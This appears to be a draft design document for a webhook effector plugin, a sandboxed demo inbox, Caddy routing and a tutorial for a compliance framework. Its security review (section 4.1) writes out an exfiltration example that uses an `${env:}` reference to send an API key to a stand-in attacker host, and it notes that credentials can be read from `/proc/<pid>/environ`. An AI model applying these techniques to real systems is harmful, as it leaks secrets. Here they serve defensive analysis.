# Design: effector tutorial on the demo environment

Status: **draft for agreement**. Nothing is implemented yet.

This covers five pieces of work, each delivered as one PR in its own repository:

1. `effector-webhook`, a generic effector plugin.
2. `demo-inbox`, which receives the webhooks and shows them.
3. local-dev wiring.
4. demo-portal provisioning (Caddy route and the portal's **Open inbox** link).
5. The docs tutorial.

Facts are referenced to `origin/main` as of 2026-12-14: api `8f29e9f`, agent `e78f36b`, demo-portal `177b4df`, local-dev `ff4dd98`, docs `5d1a8fa`, ui `f570074`.

## 0. Decisions to agree

| # | Decision | Proposal |
| --- | --- | --- |
| D1 | Where the inbox lives | **Agreed:** its own repo, `compliance-framework/demo-inbox`, published as a container image and run inside each sandbox. Not in demo-portal ([§3.1](#31-where-it-lives)) |
| D2 | Which agent runs the effector | **Agreed: the existing `slate-agent`**, which runs `apply_safe` since local-dev#142. Its config file declares the effector. No second agent. Overlays may add only `plugin-file-attestation` (trusted sources: its plugin and policies images) and set only `*:file_path` / `*:attestation_path` ([§4](#4-local-dev)) |
| D3 | How the browser reaches the inbox | **Agreed: a path, `https://<slug>.<domain>/inbox/`**, routed by the sandbox's Caddy. No ALB, certificate or DNS change ([§5](#5-demo-portal)) |
| D4 | Inbox auth | **The CCF sign-in.** Caddy `forward_auth` checks the `ccf_auth_token` cookie against `GET /api/users/me` before proxying `/inbox/*`. The inbox itself has no auth, keys or sessions ([§3.2](#32-behaviour)) |
| D5 | Where the endpoint URL lives | **Action config** `endpoints.<name>.url` / `.secret`, not plugin config ([§2.3](#23-configuration)) |
| D6 | `overridable_action_config_flags` | **None**: no config key of this plugin is safe for an overlay to change ([§2.9](#29-remote-configuration)) |
| D7 | `stale` events | **Dropped.** In phase 1 no plugin ever sees staleness ([§1](#1-constraints-checked-against-the-code)) |
| D8 | How the tutorial makes evidence fail | **The brief's premise is wrong**: the signer check passes with the Plugins tutorial's config. The tutorial sets `attestation_path` to a file that doesn't exist ([§6](#6-tutorial-outline)) |
| D9 | Inbox storage | **In memory**, capped at 500 messages. Data dies with the sandbox's disk |
| D10 | `slate-agent` exposure in sandboxes (there before this work, not caused by it) | **Done: local-dev#142, merged 2026-12-15.** `agent-slate` runs `apply_safe` and loads no `../.env`, and `worker-todo`'s `dependabot:*` is narrowed ([§4.1](#41-what-slate-agent-exposed-before-local-dev142)) |

## 1. Constraints checked against the code

| Brief says | Verified | Consequence |
| --- | --- | --- |
| Overlays can't add effector plugins or actions, add includes, remove excludes, change `effect`, turn `publish_targets` on, or touch `effector.*`, in any mode | Yes. `api/pkg/agentconfig/effector_classify.go` marks each of these `Forbidden` (`widens-effector` / `plugin-type`). Re-enabling a disabled effector plugin and adding a `rule_kind` are forbidden too | The demo agent's **file** declares the plugin, the action and both targets |
| Tutorial users only have the UI | Yes. Sandboxes only expose :80 to the ALB (`demo-portal/terraform/network.tf:101-120`) | Everything goes through the CCF UI plus the inbox page |
| Effector plugins can't produce evidence | Yes. Effectors get only `EffectorHelper`, never `ApiHelper` (`api/docs/effectors/security.md` Identity; `agent/effector/helper.go`) | Nothing in the plugin |
| Effect documents carry subject data | Yes: subject `document`s, and for people subjects, emails and Slack IDs (`security.md` "Data sent to effectors") | The inbox sits behind sign-in, and full subject documents are opt-in per action ([§2.4](#24-payload)) |
| "apply, clear, **stale**" lifecycle | **No `stale` call exists.** The plugin RPCs are `Apply`, `Clear` and `Reconcile`. `on_stale` only accepts `keep` and is handled inside the agent (`agent/internal/effector/stale.go:14-18`) | The webhook has `effect.apply` and `effect.clear` events. `on_stale` stays `keep` |
| The signer check already fails for `tutorial=plugins` | **No.** In `plugin-file-attestation-policies@v0.2.1`, every violation in `critical_file_attestation_signer.rego` needs `input.attestation.path != ""`. The tutorial sets only `file_path`, and plugin v0.2.3 has no default `attestation_path`, so the check is satisfied | The tutorial has to make it fail ([§6](#6-tutorial-outline)) |
| Removing the plugin shows the effect clearing | **No.** A stream keeps its latest status until its evidence expires, which defaults to one month (`api/docs/effectors/events-and-states.md` §evidence) | The effect clears by **fixing** the evidence, or by disabling the rule |
| Narrowing from Effective → Summary depends on an open UI PR | ui#456 merged on 2026-12-14. The UI refuses to remove the **last** include or the **last** action | The demo action has **two** includes, so there is something to narrow |

Agent facts the plugin must respect (`agent` origin/main):

- **Plugin config values are strings** (`map[string]string`). Action config is free-form `map[string]any`, and `${env:NAME}` is resolved at any depth in it (`api/pkg/agentconfig/envref.go`). For an enabled effector, an unset variable is a hard startup error.
- **Retries:**
  - The agent retries a `failed` result on a **state** effect: 30s, doubling up to 1h, until it succeeds or a newer generation arrives.
  - It **never retries event effects** (`internal/effector/deliver.go:143`).
  - Nothing tells the agent a failure is permanent.
  - The API retries webhook deliveries to the agent separately.
- **Requests carry no attempt number or idempotency key.** Dedupe has to use `effect.id` + `generation`.
- **Links are kept only if `https`.** `ListTargets` / `publish_targets` are not in phase 1.
- **Prerequisites** (not on local-dev main or in sandboxes today):
  - Images: api ≥ 0.23, agent ≥ 0.10, and a UI release that includes #456. Sandboxes run `CCF_IMAGES=latest`.
  - API settings: `CCF_EFFECTOR_SIGNING_KEY`, `CCF_WORKER_ENABLED=true`, and `CCF_EFFECTOR_ALLOW_INSECURE_WEBHOOKS=true` (the agent listener is internal HTTP).
  - An admin call: `PUT /api/admin/agents/{id}/effector {base-url}`.

## 2. effector-webhook

### 2.1 Repository

The layout copies `effector-slack-notify`, which is a better starting point than `plugin-template` (a collector):

- `main.go`: `effector.Serve(internal.New())`.
- `internal/`, `Makefile` (`build`, `test`, `lint`), `.goreleaser.yaml` (binary `plugin`, `prerelease: auto`), release-please, and the five workflow callers pinned to `compliance-framework/workflows@v1.10.0`.
- Releases go to `ghcr.io/compliance-framework/effector-webhook:vX.Y.Z`.
- Dependencies: `agent v0.10.0` (the `effector` SDK; it brings in `api v0.23.0`) and the standard library HTTP client. HMAC is short enough to implement directly, so there is no Standard Webhooks library dependency. Its tests use the spec's published test vectors.

### 2.2 Manifest

One capability:

| Field | Value |
| --- | --- |
| `effect` | `dispatch` (a label only) |
| `rule_kinds` | `state`, `event` |
| `default_on_clear` | `resolve` |
| `supports_exceptions` | `false` |
| `params_schema` | none in v1 |

There is one target scheme:

| Scheme | `value_pattern` | Means |
| --- | --- | --- |
| `webhook-endpoint` | `^[a-z0-9][a-z0-9-]{0,62}$` | A named endpoint from the action's `endpoints` config. Listing: no (not in phase 1) |

### 2.3 Configuration

**Plugin config** (all values are strings):

| Key | Default | Meaning |
| --- | --- | --- |
| `timeout` | `10s` | Timeout for each HTTP attempt |
| `max_attempts` | `3` | Attempts inside one `Apply`/`Clear`, bounded by `apply_timeout` |

**Action config** (operator-only; `${env:}` is resolved at any depth):

| Key | Required | Meaning |
| --- | --- | --- |
| `endpoints.<name>.url` | yes | Receiver URL. Must be `https`, unless the endpoint sets `allow_http: true`. No userinfo or fragment |
| `endpoints.<name>.secret` | yes | Standard Webhooks secret, `whsec_<base64>` of 24–64 bytes. Must be given as `${env:NAME}` (documented). The plugin can't check this itself, because the agent resolves the value first; the agent masks it in config reports |
| `endpoints.<name>.allow_http` | no (`false`) | Allows `http://` for internal receivers (local-dev, demo sandbox) |
| `subject_documents` | no (`false`) | Include each subject's `document`, and an event's `document`, in the payload. Off by default, because those documents can contain emails and Slack IDs |

`ValidateAction` rejects:

- unknown keys,
- an endpoint name that doesn't match the scheme pattern,
- a malformed URL or secret,
- `http` without `allow_http`.

`Configure` makes no network call.

**Why the endpoints are action config, not plugin config.** Plugin config would have to be a flat map of strings, which can't hold a map of endpoints. The bigger reason is overlays:

- A plugin config key is safe for an overlay to change whenever it matches `overridable_config_flags`. Patterns like `"*"` are common (local-dev's `slate-agent` used one until local-dev#142), and they match keys of effector plugins too.
- An action config key is only safe if it is named in `overridable_action_config_flags` as `<plugin>:<action>:<key>`.

So endpoints in action config cannot be redirected by an overlay on an `apply_safe` agent unless someone lists them explicitly. On an `apply_all` agent the change is still classified `unsafe`, and it is applied. The README says so. The demo's `slate-agent` runs `apply_safe` (D10).

### 2.4 Payload

The plugin makes one `POST` per `Apply`/`Clear`. The body follows the Standard Webhooks envelope (`type`, `timestamp`, `data`):

```json
{
  "type": "effect.apply",
  "timestamp": "2026-12-14T10:00:00Z",
  "data": {
    "endpoint": "inbox",
    "effector-action": "post-to-inbox",
    "on-clear": "resolve",
    "effect": {
      "id": "eff_7f3c", "generation": 3, "transition": "activated", "state": "active",
      "active-since": "…", "repeat-count": 0,
      "rule": { "id": "…", "name": "Attestation signer failing", "kind": "state" },
      "action": { "rule-action-id": "…", "effector-action": "post-to-inbox", "effect": "dispatch" },
      "target": { "identity": "webhook-endpoint:inbox", "scheme": "webhook-endpoint", "value": "inbox" },
      "trigger": {
        "source": "evidence",
        "subjects": [{ "id": "…", "title": "File has valid attestation and authorized signer",
                       "matched-since": "…", "entered-at": "…", "url": "https://…/evidence/history/…" }],
        "changes": { "entered": ["…"], "left": [] },
        "event": null
      },
      "exceptions": [],
      "links": { "ui": "https://…/admin/rules/…/effects/…" }
    }
  }
}
```

- `type` is `effect.apply` for `Apply` and `effect.clear` for `Clear`. `effect.transition` gives the detail: activated, updated, repeated, finished, redelivered, occurred / cleared, disabled, removed.
- The payload is the effect document **minus** `applied`, which is the plugin's own bookkeeping, and, unless `subject_documents` is on, minus `trigger.subjects[].document` and `trigger.event.document`. The schema is documented in the README as **v1**, and adding fields to it is not a breaking change.

### 2.5 Signature

The plugin uses Standard Webhooks `v1` (symmetric HMAC-SHA256):

```http
webhook-id: msg_<base32(sha256(effect-id "|" generation "|" type))[:26]>
webhook-timestamp: <unix seconds, per attempt>
webhook-signature: v1,<base64(HMAC-SHA256(secret-bytes, id "." timestamp "." body))>
content-type: application/json
user-agent: ccf-effector-webhook/<version>
```

- **`webhook-id` is deterministic** per effect, generation and type. The same generation re-sent by an agent retry, a restart replay or `Reconcile` therefore keeps its id, and receivers deduplicate on it. This is the plugin's only idempotency mechanism, and it is enough: a duplicate POST is harmless.
- The signature and timestamp are recomputed on every attempt.

### 2.6 Delivery, retries and results

- The client does **not follow redirects**: a 3xx is a failure, so the call can't be bounced to another host. It has no cookie jar or proxy and uses the per-attempt `timeout`.
- **Retrying inside the call.** Connection errors, timeouts, `408`, `425`, `429` and `5xx` are retried within the same call, up to `max_attempts`, with backoff of 1s then 2s, or `Retry-After` if it fits the deadline. Other `4xx` are not retried inside the call.
  - This matters for **event** effects, which the agent never retries.
  - For state effects, the agent's own backoff (30s up to 1h) takes over once the call returns `failed`.
  - The plugin doesn't add a slower retry loop of its own.

| Outcome | `Result` |
| --- | --- |
| `2xx` | `applied`, message `delivered to <endpoint> (HTTP 201)`. If the response has an `https` `Location` header, it becomes link `rel: receipt` ("Open in inbox"). A relative `Location` is resolved against the endpoint's origin only, so the endpoint's path and query (which may hold a token) never reach the link |
| `on_clear: none` and `Clear` | `applied`, message `on_clear none: not sent`, no request |
| Unknown endpoint (target value not in `endpoints`) | `failed`, `no endpoint "audit" in action post-to-inbox` |
| Anything else after the attempts | `failed`, with the status, or the error and the attempt count |

- Bad config returns `InvalidArgument`, and the agent refuses to start. Apply/Clear never return a Go error.
- **refs:** `{"last": {"webhook-id", "type", "generation", "http-status", "at"}}`. These are for people reading the effect view and for `Reconcile`.

### 2.7 Transitions, `on_clear`, `on_stale`

- **Every transition** produces exactly one POST, with the transition in the body. The plugin doesn't interpret transitions: a generic webhook passes them on. `repeated` and `finished` (reminders) and `occurred` (event rules) are sent the same way.
- **`on_clear`:**
  - `resolve` and `revert` both send `effect.clear`. The body carries `on-clear`, so the receiver can tell them apart.
  - `none` sends nothing.
- **`on_stale`** stays `keep`, the only value in phase 1. Nothing is sent, because the plugin is never told when the agent goes stale. If later phases add stale behaviours that reach plugins as Apply/Clear, they will flow through unchanged.

### 2.8 Reconcile

`Reconcile` **re-sends only what may not have arrived**:

- It re-sends an effect whose `applied.generation` is older than its `generation`, or whose `applied.status` is `failed`, including `Clear` for inactive effects unless `on_clear: none`.
- Effects already reported `applied` for their current generation are left alone, so Reconcile normally makes no HTTP calls.
- An in-memory `sent[effect-id] = generation/type` map stops it re-sending something it delivered moments ago whose status report hasn't reached the API yet. If that guard is lost on a restart, the deterministic `webhook-id` makes the duplicate harmless.
- Each re-send is a **single attempt**, with no retries inside the call: the agent holds the plugin for the whole Reconcile, and the agent's state retry and the next Reconcile cover failures.
- It starts no new send once the time left before the call's deadline is under one `timeout` plus 1s, so the response with the outcomes so far gets back before the deadline.
- It returns outcomes only for effects it sent.

**Why not "re-send if the inbox lacks it":** that would mean querying the receiver, and a generic webhook has no read API. It would tie the plugin to the inbox.

### 2.9 Remote configuration

The plugin adds no entries to `overridable_action_config_flags` (the README says so). The classifier compares action config by **top-level key** (`api/pkg/agentconfig/effector_classify.go`), so an entry could only name `endpoints` as a whole (`webhook:<action>:endpoints`), never `endpoints.*.url` alone: listing it would make every endpoint's URL, secret and `allow_http` overridable together. For each part:

- **`endpoints.*.url`:** changing it sends effect data, subject titles included, to another host. It is redirection and must never be safe.
- **`endpoints.*.secret`:** a new `${env:}` reference is already `unsafe` or `forbidden` by the classifier's environment rule. Listing it would only weaken that.
- **`subject_documents`:** turning it on sends more personal data. This is the same reasoning as `publish_targets: true`.
- **`allow_http`:** a downgrade.

No key changes only presentation, so the list stays empty.

Plugin config (`timeout`, `max_attempts`) is harmless to override. The README still recommends against `overridable_config_flags: ["*"]` on effector agents.

### 2.10 Code layout, tests, PR

| Path | Contents |
| --- | --- |
| `internal/plugin.go` | Describe, Configure, ValidateAction, Apply, Clear, Reconcile |
| `internal/config.go` | Plugin and action config parsing, plus JSON Schemas |
| `internal/payload.go` | Effect document → payload projection and redaction |
| `internal/sign.go` | Standard Webhooks signing |
| `internal/send.go` | HTTP client, in-call retries, result mapping |

Tests:

- An `httptest` receiver that verifies signatures.
- Table tests for every transition, `on_clear`, each status code and retry case, redirects, deadlines and redaction.
- The Standard Webhooks spec test vectors.
- A gRPC round-trip via `plugin.TestPluginGRPCConn`, as slack-notify does.

The PR is about 700 lines excluding tests, plus a README with a full agent config example.

**Bootstrapping:** `compliance-framework/effector-webhook` has no commits, so there is no `main` for a PR to target. Someone has to push an initial commit (README + LICENSE) first. This is open question Q1 ([§8](#8-open-questions)).

## 3. demo-inbox

### 3.1 Where it lives

| | Own repo (proposed) | Inside demo-portal (one inbox in the portal) |
| --- | --- | --- |
| Where it runs | A container in every sandbox, from the local-dev compose stack, like the API and UI | In the portal process. Sandboxes POST over the internet to `https://<domain>/api/inbox/<slug>` |
| Auth | The sandbox's CCF sign-in, checked by Caddy (D4) | The portal's own LinkedIn session, for free |
| Data expiry | Free: it lives on the sandbox's disk, which is deleted on termination | Needs purge logic in the reaper. It is also lost on every portal deploy (each merge to main) |
| Blast radius | One sandbox's data | Every sandbox's subject data in one long-lived process |
| local-dev (step 3) | Just an image in compose | Needs the portal running with fakes, or a separate binary |
| ALB / TLS | None: a path on the sandbox's own host | None |

I recommend **its own repo**, for two reasons:

1. Sandboxes never run demo-portal code. They run local-dev's compose stack with ghcr images, and demo-portal only builds a private ECR image for the portal itself.
2. local-dev needs the inbox (step 3) before demo-portal changes (step 4).

A central inbox would also put every sandbox's subject data in one long-lived, frequently redeployed process. It would be useful outside the demo too, for anyone trying `effector-webhook`. demo-portal's share of the work is only the Caddy route and an **Open inbox** link.

There are two cheaper alternatives if you'd rather not create a repo:

- Put it in local-dev and have compose build it at boot. This is how the uncommitted `fakeslack` proof of concept works. It is not reusable, and every sandbox runs a Go build on boot.
- Put it under `cmd/` in this repo, sharing the payload types. This mixes a plugin release with a container release.

### 3.2 Behaviour

It is a Go program built only on the standard library (`net/http`, `html/template`, `crypto/hmac`), with a distroless image on `:8080`.

| Route | Auth | Does |
| --- | --- | --- |
| `POST /hooks/{endpoint}` | Standard Webhooks signature with `INBOX_WEBHOOK_SECRET`. Timestamp within ±5 min, body up to 1 MiB, `webhook-id` deduplicated | Stores the message and answers `201` with `Location: {INBOX_PUBLIC_URL}/m/{id}` |
| `GET /`, `GET /m/{id}` | None in the inbox; the proxy in front of it (D4) | Server-rendered list and detail pages. All links are relative, so the pages work under `/inbox/` |
| `GET /healthz` | none | `200` |

- **Storage:** an in-memory ring buffer of 500 messages, newest first. Duplicate `webhook-id`s update a "seen ×N" counter instead of creating a second message, which shows retries in the tutorial.
- **Retention:** messages last as long as the process. On the demo they also die with the sandbox, whose EBS disk is deleted on termination. A restart (for example a sandbox update that recreates the container) empties the inbox. CCF's effect view stays the record. Persisting to a volume would add about 60 lines if you want it.
- **UI** has no JavaScript and refreshes every 10s with `<meta http-equiv=refresh>`.
  - Each row shows the time, endpoint tab (`inbox` / `audit`), `type` + `transition`, rule name, target, subject titles linking to CCF evidence, a "signature verified" badge, and the link to the CCF effect (`links.ui`).
  - The detail page shows headers and pretty-printed JSON.
  - Everything goes through `html/template` escaping, under the CSP `default-src 'none'; style-src 'self'; img-src 'self'; form-action 'none'; base-uri 'none'; frame-ancestors 'none'`, plus `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer` and `Cache-Control: no-store`. Links from the payload are rendered only if they are `http(s)`.
- **Same origin as the CCF UI (D3).** The UI signs in with the `ccf_auth_token` cookie (`HttpOnly`, `Path=/`, `SameSite=Strict`), so on the demo the inbox pages share an origin with a signed-in session. An XSS in the inbox could therefore call the API as the user. It is contained by:
  - `html/template` escaping;
  - a CSP that allows **no script at all**, so even a missed escape cannot run code;
  - Caddy removing `Cookie` and `Authorization` before proxying, so the inbox never sees the user's token;
  - the inbox setting no cookies of its own.
- **Auth is the proxy's job.** The inbox listens on the compose network and on `127.0.0.1:8090` on the host, never on a public port. On the demo, Caddy checks the CCF sign-in (D4, [§5](#5-demo-portal)). In local-dev, `http://localhost:8090` is open, like the rest of the local stack. Containers on the compose network can read it without signing in. That network is the sandbox's own.
- **Config:**
  - `INBOX_WEBHOOK_SECRET` (`whsec_…`)
  - `INBOX_PUBLIC_URL`, used for the `Location` receipt: `https://<slug>.<domain>/inbox` on the demo, `http://localhost:8090` locally
  - `INBOX_MAX_MESSAGES`
- **Release:** an image at `ghcr.io/compliance-framework/demo-inbox:vX.Y.Z` (the docker build workflow used by the api and ui), with release-please. The PR is about 600 lines excluding tests.

## 4. local-dev

local-dev main has no effectors yet; it already has the D10 lock (local-dev#142). The uncommitted proof of concept in your local checkout (`compose/effectors.yml`, `demo-agents-effectors.yml`, `scripts/effectors.sh`, `fakeslack`) is a useful reference. This PR starts from origin/main and doesn't touch that work.

- **`compose/effectors.yml`**, an overlay on `api.yml`, sets:
  - `CCF_WORKER_ENABLED=true`
  - `CCF_EFFECTOR_SIGNING_KEY=/effectors/keys/signing.pem` (read-only mount)
  - `CCF_EFFECTOR_ALLOW_INSECURE_WEBHOOKS=true`
- **`compose/demo-agents-slate.yml`** (changed) and **`compose/inbox.yml`** (new):
  - `agent-slate` additionally loads `env_file: ./.effectors/webhook.env` (`INBOX_WEBHOOK_SECRET`). Its agent image moves from the `0.9.0` default to an effector-capable release (Q3).
  - `inbox`: `ghcr.io/compliance-framework/demo-inbox`, `env_file: ./.effectors/webhook.env`, `INBOX_PUBLIC_URL` from `${LOCAL_DEV_INBOX_PUBLIC_URL:-http://localhost:8090}`, port `127.0.0.1:8090:8080`.
- **`demo-agents/versions/slate/config.yml`** gains the effector. Everything else stays as it is:

  ```yaml
  daemon: true
  verbosity: 1
  api: { url: http://api:8080 }
  effector:
    listen: 0.0.0.0:8443
    public_url: http://agent-slate:8443
  plugins:
    webhook:
      type: effector
      source: ghcr.io/compliance-framework/effector-webhook:v0.1.0
      actions:
        post-to-inbox:
          description: Post effect events to this environment's inbox
          effect: dispatch
          targets:
            include: ["webhook-endpoint:inbox", "webhook-endpoint:audit"]
          on_clear: resolve
          config:
            endpoints:
              inbox: { url: "http://inbox:8080/hooks/inbox", secret: "${env:INBOX_WEBHOOK_SECRET}", allow_http: true }
              audit: { url: "http://inbox:8080/hooks/audit", secret: "${env:INBOX_WEBHOOK_SECRET}", allow_http: true }
  remote_config:              # unchanged: as on main since local-dev#142 (D10)
    mode: apply_safe
    poll_interval: 15s
    trusted_sources:
      - "ghcr.io/compliance-framework/plugin-file-attestation:*"
      - "ghcr.io/compliance-framework/plugin-file-attestation-policies:*"
    overridable_config_flags: ["*:file_path", "*:attestation_path"]
  ```

  One agent (D2) means:
  - **The "clean slate" is no longer empty.** Effective → Summary lists the `webhook` plugin from the start. The Plugins tutorial says "A clean-slate agent has none" and "No plugins configured" twice, with three screenshots. The docs PR updates that copy and those screenshots. The config file's header comment ("This file deliberately runs NO plugins") and `demo-agents/overlays/README.md` change too.
  - **Clearing or reverting an overlay never removes the effector.** It is in the file, and the classifier compares overlays with the file. A tutorial user can remove it with an overlay (narrowing is safe), and getting it back only takes a revert.
  - **Unsafe edits to the effector wait.** Changing `endpoints.*.url`, `on_clear` or `subject_documents`, or adding a new `${env:}` reference, is `unsafe`, and `apply_safe` refuses it (`unsafe-changes`). Widening is forbidden in every mode. Adding `plugin-file-attestation` stays safe: its source and policies are trusted, and `file_path` / `attestation_path` are overridable. The effector plugin is declared in the file, so `trusted_sources` doesn't need to list it, and none of its keys are overridable.
  - `agent-slate` loads no `../.env` (D10), so the webhook secret comes only from `./.effectors/webhook.env`.

- **`scripts/effector-setup.sh`** is idempotent and bash 3.2 compatible. It:
  1. Generates `compose/.effectors/keys/signing.pem` (Ed25519) and `compose/.effectors/webhook.env` (`INBOX_WEBHOOK_SECRET=whsec_…`) if they're missing. Both are gitignored.
  2. Calls `PUT /api/admin/agents/{slate-agent id}/effector {"base-url":"http://agent-slate:8443"}`. `slate-agent` is already registered by `register-slate-agent`.
  3. Waits until `GET …/effector` shows `ready`.
- **Wiring:** `compose/effectors.yml` and `compose/inbox.yml` go into `STACK_SLATE` and `STACK_EVERYTHING` (`scripts/do`). `demo-up-slate` runs `effector-setup` after `register-slate-agent`. New target: `effector-e2e`.
  - `effector-e2e` proves the loop through the API: create a rule that is true on any evidence with label `e2e=effector`, post one failing evidence, poll until the inbox has `effect.apply` with a valid signature, post passing evidence, then poll for `effect.clear`. It ends with `docker compose down` and leaves nothing running.
- **Image pins:**
  - The defaults move to effector-capable releases once they exist (api 0.23, agent 0.10, ui with #456).
  - Until then, `CCF_*_IMAGE` overrides are documented.
- README and `docs/EFFECTORS.md`: how to open the inbox locally (`http://localhost:8090`).

### 4.1 What slate-agent exposed before local-dev#142

Kept as the record behind D10. It was not caused by the effector work, and local-dev#142 (merged 2026-12-15) closed it. Verified then on `origin/main` of agent, local-dev and demo-portal.

Until #142, a tutorial user could do these things from the UI on `slate-agent`, because of `apply_all`:

- **Add a plugin from any OCI registry.** An untrusted source is `unsafe`, so it is applied. The agent downloads it and runs it as a child process, which is arbitrary code.
- **Add a new `${env:NAME}` reference to a trusted plugin.** That is also `unsafe` and applied. Only `CCF_API_AUTH_*` is forbidden. For example, `file-attestation`'s `file_path: https://attacker.example/?k=${env:CCF_AI_API_KEY}` makes that plugin fetch the URL. No untrusted code is needed.

Either way, the user gets:

| Resource | Reachable? | Why |
| --- | --- | --- |
| **Shared demo secrets in `.env`**: the `SANDBOX_ENV` Secrets Manager values, which `terraform/sandbox.tf` describes as GitHub plugin tokens. `update.sh` also checks for `CCF_AI_API_KEY` | **Yes** | `agent-slate` has `env_file: ../.env`, and the agent passes its whole environment to plugins except `CCF_API_AUTH_*` (`agent/cmd/agent.go` `pluginEnviron`). These secrets are the same in every sandbox, and anyone with a LinkedIn account can start one |
| `slate-agent`'s own API credentials | Yes, with code execution | They are removed from the plugin's environment. But the plugin runs as root in the same container (distroless, no `USER`), so it can read `/proc/<agent pid>/environ` |
| The sandbox's Postgres | Yes, with code execution | Same compose network, `postgres` / `postgres` (`compose/common.yml`, `api.yml`). That gives full control of that sandbox's CCF, which the user already owns as admin |
| The internet | Yes | Sandbox egress is `0.0.0.0/0` (`terraform/network.tf`). That allows exfiltration and abuse from our AWS IPs |
| The instance role (Secrets Manager, local-dev deploy key) | **No** | IMDSv2 is required with a hop limit of 1 (`ec2.go`), so containers on the bridge network can't get a token |
| The Docker socket or host | No | Not mounted, not privileged |
| Other sandboxes or the portal | No | Their security groups only accept the ALB and the portal |

`apply_safe` refuses both of these routes: untrusted sources and new env references are `unsafe`. The Plugins tutorial only makes safe changes (a trusted source, `file_path` / `attestation_path`, labels), so it still works; its copy names `apply_all` three times and is being fixed separately. local-dev's old `overlays/slate/01-github-settings.json` added an env reference; #142 replaced it with `01-file-attestation.json`.

Fix options (D10):

- (a) Give `agent-slate` in sandboxes no shared secrets. Don't load `../.env` into it, or load a filtered copy. The tutorials use public files only. Code execution and outbound abuse remain.
- (b) Run `slate-agent` in sandboxes with `apply_safe`, by rendering the mode in `resolve-images.sh`'s copy of the config. local-dev keeps `apply_all`. This closes both routes and makes the effector's URL truly locked.
- (c) Both.

**Decision:** (c), both, shipped in local-dev#142 before the five, and wider than (b): the mode lives in the config file itself, so local-dev runs `apply_safe` too.

- `agent-slate` runs `apply_safe` and loads no `../.env`. Sandboxes never get an opt-in. Overlays may add only `plugin-file-attestation` and its policies, and set only `*:file_path` / `*:attestation_path`.
- `worker-todo` (showcase) is `apply_safe` but lists `dependabot:*`. That makes `token`, `app_id`, `private_key`, `private_key_file`, `organization` and `user` safe to change, so an overlay could point our token at another organization, or read a local file as a key. The flag is narrowed to `dependabot:included-repositories`.
- The other showcase agents are already locked. The kind `ccf-agent` and `worker-jumpserver` have no `remote_config`, so they never apply an overlay (`report` with credentials, `off` without). `worker-jumpserver` is also behind a compose profile.

**Left open, accepted for now:** an overlay can still point `file_path` at a local file (for example `/proc/1/environ`, which holds `slate-agent`'s own API key) or at an internal URL. The v0.2.1 policies print only digests, but the content reaches the policy input.

## 5. demo-portal

Sandboxes receive local-dev's compose stack automatically (`compose-up-slate`): new ones clone `LOCAL_DEV_REF` at launch, and running ones only move to it when the portal sends a new update script, on any portal deploy or a Deploy run with **Update every running sandbox**. A local-dev merge alone doesn't reach running sandboxes. The inbox is a path on the sandbox's own host (D3), so the **ALB, certificate, DNS and IAM are unchanged**. The demo-portal PR only adds the following.

- **Caddy**, in user data (`bootstrap/user-data.sh.tmpl`), before the default UI handle:

  ```caddyfile
  redir /inbox /inbox/ 308
  handle /inbox/hooks/* {
  	respond 404                      # agents post inside the compose network, never through Caddy
  }
  handle_path /inbox/* {
  	forward_auth 127.0.0.1:8080 {    # the API: 2xx only with a valid ccf_auth_token cookie
  		uri /api/users/me
  		@denied status 401 403
  		handle_response @denied {
  			redir * / 302                # the UI's sign-in page
  		}
  	}
  	reverse_proxy 127.0.0.1:8090 {
  		header_up -Cookie                # the inbox never sees the CCF token
  		header_up -Authorization
  	}
  }
  ```

  The exact `forward_auth` syntax gets checked against Caddy 2.8.4 when implementing.
- **Inbox URL:** `update.sh` exports `LOCAL_DEV_INBOX_PUBLIC_URL=https://<slug>.<domain>/inbox`, so the `Location` receipt links to it. That is the only value the inbox needs from the portal. The webhook secret is generated on the sandbox by local-dev's setup script.
- **Portal:** the ready card shows **Open inbox** (`https://<slug>.<domain>/inbox/`) next to the environment URL, for `slate` sandboxes. The portal has no new route and no new key.
- **Existing sandboxes:** the Caddyfile is written only by user data, so sandboxes launched before this deploy have no `/inbox` route (it falls through to the UI). The tutorial asks for a new environment. Moving the Caddyfile into `update.sh` would fix that, but it isn't needed.
- **Feedback CORS:** unaffected.
- **Teardown:** nothing new. Terminating the instance deletes the disk, which holds the messages and the webhook secret.
- **Tests:**
  - Rendered-script tests check that user data contains the `/inbox` routes, that `/inbox/hooks/*` is refused, and that it stays under 16 KiB gzipped.
  - A ready-card test for the **Open inbox** link on `slate` sandboxes only.

## 6. Tutorial outline

The page is `docs/tutorials/effectors.mdx`, added after `tutorials/plugins` in `sidebars.js` and listed in `index.md`. It takes 10–15 minutes and is written last, with screenshots from a real sandbox.

1. **Create a demo environment** (the `_start-demo-environment` partial). Note that environments created before the launch date have no inbox.
2. **Meet the effector.** Open Integrations → Agents → `slate-agent` → Configuration → Effective → Summary. Next to anything you added in the Plugins tutorial, the file's own `webhook` plugin shows the action `post-to-inbox` with targets `webhook-endpoint:inbox` and `webhook-endpoint:audit`. In the portal, click **Open inbox**, or go to `https://<your environment>/inbox/`: it is empty. Checkpoint.
3. **Make evidence fail.** On `slate-agent`, add `file-attestation` exactly as in the Plugins tutorial (or **Revert** to r1 in History if you just did it). Also set:
   - `attestation_path` = `https://raw.githubusercontent.com/compliance-framework/plugin-local-ssh/main/README.md.sigstore.json` (it doesn't exist);
   - schedule `* * * * *`.

   Save. Evidence → `tutorial=plugins` then shows **File has valid attestation and authorized signer: not satisfied** ("Attestation for tracked file does not exist"). Checkpoint.
4. **Create a rule** (Admin → Rules → New):
   - Source: evidence.
   - Condition: status `not-satisfied`, label `tutorial=plugins`, title "File has valid attestation and authorized signer". The exact builder fields and CEL get confirmed against the UI when writing.
   - Action: agent `slate-agent`, action `post-to-inbox`, fixed target `webhook-endpoint:inbox`. Save.
5. **Watch the effect.** The rule's effect turns active, then applied, with an **Open in inbox** link (from the `Location` receipt). The inbox shows `effect.apply · activated` with the subject and a link back to the evidence and to the effect. Checkpoint.
6. **Clear it.** Remove `attestation_path` and save. At the next collection the evidence is satisfied, the effect turns inactive, and the inbox shows `effect.clear · cleared`.
   - Accordion: removing the plugin would **not** clear it, because the stream keeps its last status until its evidence expires.
   - Accordion: disabling the rule clears with `disabled`.
7. **Narrow the effector.** On `slate-agent`, go to Configuration → Effective → Summary → `post-to-inbox`.
   - Remove the include `webhook-endpoint:audit`, then **Review & save**. Narrowing is safe, so it applies in any apply mode, and the agent goes **In sync**.
   - Then try to widen: the include editor only removes, `effect` and `publish_targets` are locked, and the tooltip explains that widening is forbidden in every mode.
